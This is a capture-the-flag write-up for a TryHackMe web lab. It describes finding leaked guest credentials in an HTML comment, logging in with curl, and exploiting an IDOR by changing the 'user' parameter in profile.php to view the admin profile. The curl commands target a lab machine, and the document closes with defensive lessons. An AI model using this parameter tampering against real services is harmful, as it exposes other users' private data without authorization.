# 🔓 Authentication Anywhere

**Platform:** TryHackMe | **Difficulty:** Easy | **Category:** Web Security / IDOR

## 📖 Scenario
A login service called "Authentication Anywhere" claims to be fully secure and that no user can view another user's confidential information. The goal is to prove otherwise by accessing another user's profile.

## 🧰 Tools
`curl`, OpenVPN (to reach the lab machine)

## 🔎 Methodology
1. Connected to the lab VPN and fetched the login page:
   ```bash
   curl -i http://MACHINE_IP
   ```
   The response headers revealed the backend technology:
   ```
   X-Powered-By: PHP/8.0.19
   ```
   and the login form pointed to `/index.php`, confirming a PHP backend (PHP generates the HTML sent to the browser, which is why the page still looks like plain HTML).

2. The page source contained a hidden developer comment:
   ```html
   <!-- use guest:guest credentials until registration is fixed. "admin" user account is off limits!!!!! -->
   ```

3. Logged in with the `guest:guest` credentials, saving the session cookie:
   ```bash
   curl -i -c cookies.txt -d "username=guest&password=guest" http://MACHINE_IP/index.php
   ```
   The server responded with a redirect:
   ```
   Location: profile.php?user=guest
   ```
   revealing that profiles are looked up by a **username parameter in the URL**, with no server-side check that it matches the logged-in session — a classic **IDOR (Insecure Direct Object Reference)**.

4. Reused the session cookie and changed the `user` parameter to other usernames:
   ```bash
   curl -i -b cookies.txt -L "http://MACHINE_IP/profile.php?user=admin"
   ```
   This returned the `admin` profile — including the flag — while still authenticated only as `guest`.

## 🎯 Vulnerability
**IDOR (Insecure Direct Object Reference):** `profile.php` trusts the `user` GET parameter to decide whose data to display, instead of using the authenticated session to determine the current user. Any logged-in user can view any other user's profile by simply changing this parameter.

## 🔗 Related Room
- [IDOR](https://tryhackme.com/room/idor)

## 🚩 Flag
`flag{...}` *(redacted)*

## 💡 Lessons Learned
- Response headers (`X-Powered-By`) and `.php` endpoints reveal the backend technology even when the output looks like plain HTML.
- HTML comments in page source sometimes leak credentials or hints left by developers.
- Never trust a user-supplied parameter to decide which record to display — always enforce authorization server-side, based on the authenticated session, not on client input.
